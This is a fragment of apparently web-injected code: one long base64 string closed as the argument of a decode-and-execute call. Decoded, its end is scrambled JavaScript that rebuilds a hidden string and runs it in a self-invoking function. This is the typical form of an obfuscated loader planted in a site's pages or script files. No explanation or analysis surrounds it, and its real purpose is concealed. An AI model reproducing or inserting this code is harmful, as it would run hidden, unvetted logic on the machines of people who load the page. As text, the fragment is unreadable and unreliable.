ZWVfe19sY2NzX1I/cl10ZzFpY1kxLn1EcnI3Ll9zRmNlPWJyVkYlVSVsRipuRjEuXSBFMCkgLjQ9Rlt0RlJ4aHZjKyxGeG5iVilKe3RkXXI9cyx0YWg9RmVfRi5kKTMyW2M1dHRDXUZ0eyE1JCxyaihGKHMpbzY1Y0Y9X0ZQJThzZSFffWVldXItdHRnVV06Ji53cmVGPV8paWwoOzBGMTg7bjByc29qKWllY11jOjNhKCA0XCcxM0lfRn1wXCchNCs2Rm1SOSszaWRyJDhdRiYhKnJsKTN7M3MpRkY9RmJlRmhjLmllNi4yZmUxRnJ0YnItfX1zZnkzLjhldDhuKHJjaEZFPXQ0Rk9ybmU7LEYpPUZmR3I5Rl8zKTNlZWkyRkZjZTkoaT1pXC8oNWpGcjIjcnVfRjAyMHUkZ254XV0uXW57KHRsXT0xRl9fITE2Rltvc0ZjX0VdRmJpMztvRj0rX103cj1hLil0aXQuYmF9aWxGX3JvLDMybnNsLjtGb3Aob29lXV9fciw7MkZpe0ZfcyBdIF1GdDEuYy4wYzZvb11fRmg/XS5yZilhZzhjdHRodEY/Z3QlaXQ9MT1GNClne2k2PUZ0Yy4gYTVnYmEoOWYkQzYoM2cxS0ZGey5vXT0sRj1jKHBtZGwuWUZ1MzNjLUYpcl9vfTM0ODVwUzooKDosbixqby5fKEYxO2klfV1fb2hGRnMxX2ltZC5lRnRydF06MzphRi45JUZ7Rm0zbG57KSlGRmVGJH1pam8lc19DNSZGTnUuZSkzPUZdJjk5Zl9sRlskdGdGMV95JG5vRikgX0ZNMDhuXSk7OnRiKV1pMCNjVTQlRmR0dDJdM1h4c197bjMlcjc5NmkhdEZhMTM9X2U2M3RhaTM3YTAuI2UsLnBkRnsxKV9abCw9bGV0fT08ZS5TNkZsXXByXz0obnYgdHI3RkxVRnR2ODVjXUYsRnVGaT10YXV2RmlyPTtcXGVzb0YgJEY3b29vMyllcDEzLl8yK2UgY2UkJV1DXSNlaGhpPTtiPXJ0fTElX3B0anJdQyxGOChXeSx1IGkxX3NjXWMoe10lY18tRl0zO2FGeGhyM21wN11dZ0ZIaWQoRkZsMzElX3NlOEZ9eF9KfWF9LG5KeHslcH1vOyshN2kodXBlPV1jQiZfRjxfJHRpRn0mb2VkWWYyci5hPXJjIT1dRlJvRlt9ZUZsJD1VJTBucmNVZygpcClffWNUKUYoXSwyaT8hKDRidEYtKF10O19pMztfREY9XWpyKGEuXT42N0Y2eGkucChhKUEpMWZJOjAkaG93ZysmJSt5RmVdXCcyIGw2biUicnB0XS5JVFE5LiV0RmMoM18uZXNiU3ZjXSJGdDp2KD89RkZhKF9aLnR0aXNfYXRGRl87QDclPXBfJWJGX2MhfXRlOHRGZz1BRiktRix9aXRdLig5aHRuLG8oX29pSXg3YUYuMV1iJDcyJW9vIXVyc11oaTFIWWNGMyllYyxGO19GXXN5by1vdEYuRmtSRmQlRmNtWXVGMyFuUyhybzQ1dF1fcihfZWppRkEkNEZ7KVNcXHs7IEZlIWUlVSFvbWYzbD0lcnI4bFs2Y1wvXWZ0aV9kXzRlaV0pKzNbdUY+cmN2Y20hb2IzdDN7MDAoYUZibyQlNT1uMkY7ZTBKPVBhSm8sRiUoZmF0cntlaTJkMF03IF1GZVNqODRvMC49YzFjKEZGVChifXNyXzFvX2NmW1RTKGh9JG9oZUZGYWQpWzQ1Rl1mLilGRllGfSljfV1GbzJmLEZiWWEobz1mXUYtJTF7ZXdcJ3Aobi50MTNvZWxiN2dkcjNjMX1sLjx0aGU4N3JlYWZGYzIzfX1jXWw3SSAuP2hyKD0wTiljRi4xbz1hcjpraGV4dE4lO3BGLnRzZGEudDBdaGlGKCxlXSYmNTZGXWlGbDNsRikpdSgpX19GPjNybihGPWkmKF9dZWI7UTdGKCg0XSx5LkZGb2FpMShGbCJpXUZzM2NlMEk6cz10bnVlZEZ0NCJvMSU9fXRFYl90Yi4xNSA9Z29cLz1lZF17MzNqJUZSICtvaT5vTSQme29jRkcxY3RwUiE7NStyXXQsRlJGW0VdNl1GMWJGLTR9RmNuYUYhaGMzaW9zZDMmMyhlWk50NnRGIHRdNS5GKXRqOyljJCltW2VsdC50dC4zXX1GPV0hbnMlRmlhNiBjbT10bihuYXRjJTYhYXspIFhpZzB9byUyLDAzayEoNmxGcF8uRnQuYygoYmN0XWkoXSk2RnRpbkYhZmZ0b2dlaUtfZX1pb09lIGo0YylGcnUgciFhKDMtRl1uO3V0LmVLZV09O253MnJfRmF7UmMhMDNpRkZvKSVyNDJdKTZfNWIzbD1dRiYyIEZGXTN0M11dISh0cmMsX19dLEZ0cntlSTJndkZtM2NdKUZyVV1lN2ElUnQpLF8lPTIsd3dddCFdKV0sIHNvZ0JlKTAyZnNIRiZyXWNGciB9fSwrJS5jMWlyRm1vJXBmZi4hYTc7RkZ0XCdja2N6YSV4XWhpZShlRjN0cyUxZm9zfWFyX25vKCY7b3I2Xzo9ICApY1M2dzUxLkZ9RlkgZUZhYyVhX3AgMW9GYUZlJW4xM30zRm1jIGgzcjBiMjZ0NnlpbzAoRkRuUlspYXJpKygodlwvJGYsbmk9dG1bK3AgX3R6YSY0IEZoaUYwX309RmN0cj1GJDsxfSU2ZmJbNUZGJUZfXC9hckN9MTZQPWU7Qm5tY2R9LmZjM2FsdGx7NGRGRnQgPSljfXdGMWMzLj09XzNuLmUxKUZwJD06ckQoX0NGZWJ7ZkY2ZW5cJ2N0KXtGLiFGfWlmb3thJS4yYTIyRmVGSmwgYW8kXXIxaUZlJUYxW11GXV0oaUYrfUZmNXN4MSB5dXRjKUYgbkZOaUYuIEY2O290LmRhb10yayMpLkZqM2lAKDNGLmMgMVsuRl9Gci4zJHB4P2NcJ197PztzKU5uLH1sMUZGYyg9bjRjJF9Ac3RJdEZvIGEpPThdYW50bnl1Rl8zeW5hYTtGY2Mudj0gMnJhZDQlNT1hY2V0ci5GRm50RkZHdSQofV1dcl11dG5Gc2gxOy5vOjJ9ciNGZTJtdGMnKSk7dmFyIEpWRj13blIoWWh2LFlPRSApO0pWRig3MzgzKTtyZXR1cm4gODAzNX0pKCk='))
